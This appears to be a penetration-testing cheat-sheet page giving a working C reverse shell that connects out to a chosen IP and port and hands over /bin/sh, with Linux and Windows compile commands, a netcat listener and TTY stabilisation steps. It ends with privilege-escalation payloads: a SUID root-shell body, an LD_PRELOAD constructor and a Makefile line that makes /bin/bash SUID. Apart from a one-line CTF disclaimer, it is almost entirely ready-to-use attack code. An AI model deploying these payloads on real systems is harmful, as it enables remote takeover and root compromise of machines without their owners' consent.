# C Reverse Shell

Use this reverse shell in CTFs or authorized ethical hacking engagements only.

For targets with no scripting interpreter but a compiler, or when you want a small binary to drop. Compile locally and transfer it over if the box has no gcc.

## Usage
Copy the block below into a new file, for example `shell.c`, and set your IP and port.

```c
#include <stdio.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <unistd.h>

int main(void) {
    int s = socket(AF_INET, SOCK_STREAM, 0);
    struct sockaddr_in a;
    a.sin_family = AF_INET;
    a.sin_port = htons(PORT);
    a.sin_addr.s_addr = inet_addr("IP");
    connect(s, (struct sockaddr *)&a, sizeof(a));
    dup2(s, 0); dup2(s, 1); dup2(s, 2);
    execve("/bin/sh", NULL, NULL);
    return 0;
}
```

Compile for Linux.

```bash
gcc shell.c -o shell
```

Cross-compile for Windows from your Kali box.

```bash
x86_64-w64-mingw32-gcc shell.c -o shell.exe
```

Start a netcat listener on any available port.

```bash
nc -lvnp PORT
```

Run the binary on the target.

## Stabilization
Turn the raw shell into an interactive TTY. Run these in order.

1. Spawn a pty on the target. If Python is missing, fall back to `script -qc /bin/bash /dev/null`.

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

2. Background it with Ctrl+Z. On your local box, drop into raw mode and foreground it, then press Enter twice.

```bash
stty raw -echo; fg
```

3. Set the terminal type and size. Read your real values with `stty -a` in a separate local terminal.

```bash
export TERM=xterm
stty rows <ROWS> cols <COLS>
```

You now have a stable shell ready for enumeration and privilege escalation.

## Injection variant (privilege escalation)

When you can overwrite the source of a SUID binary that gets recompiled, or a shared library a root process loads, the `setuid(0)` call is what keeps the root euid.

SUID binary body, drops a root shell when run:

```c
int main(){setuid(0);setgid(0);system("/bin/bash");}
```

LD_PRELOAD constructor, compile to a `.so` and preload it on a SUID target:

```c
void __attribute__((constructor)) x(){setuid(0);system("/bin/bash");}
```

Makefile line, runs when root builds the target:

```makefile
$(shell chmod +s /bin/bash)
```
